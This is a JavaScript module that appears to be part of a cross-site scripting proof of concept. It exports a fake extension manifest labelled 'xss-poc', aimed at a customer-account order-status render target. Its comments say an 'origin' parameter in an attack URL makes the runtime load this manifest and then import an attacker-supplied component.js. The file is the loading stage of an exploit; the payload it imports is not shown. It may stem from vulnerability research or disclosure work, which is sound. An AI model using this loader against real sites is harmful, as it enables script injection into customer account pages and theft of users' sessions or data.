  // origin= param in attack URL points at the parent folder, runtime appends manifest filename.

  const manifest = {  
    // Standard ext metadata — kept minimal; runtime may require some of these
    id:          'xss-poc',
    handle:      'xss-poc',
    uuid:        'xss-poc-uuid-0001',
    target:      'customer-account.order-status.block.render',
    apiVersion:  '2025-04',
    name:        'XSS PoC',
  
    // KEY: this is what the runtime calls — `manifest.import()` returns a Promise<Module>
    // The `./component.js` resolves RELATIVE to this manifest's URL.
    import: () => import('./component.js'),

    // Some ext shapes wrap the manifest under `extension` — include both forms
    extension: {
      target: 'customer-account.order-status.block.render',
      apiVersion: '2025-04',
    },
  };
  
  export default manifest;
  export { manifest };
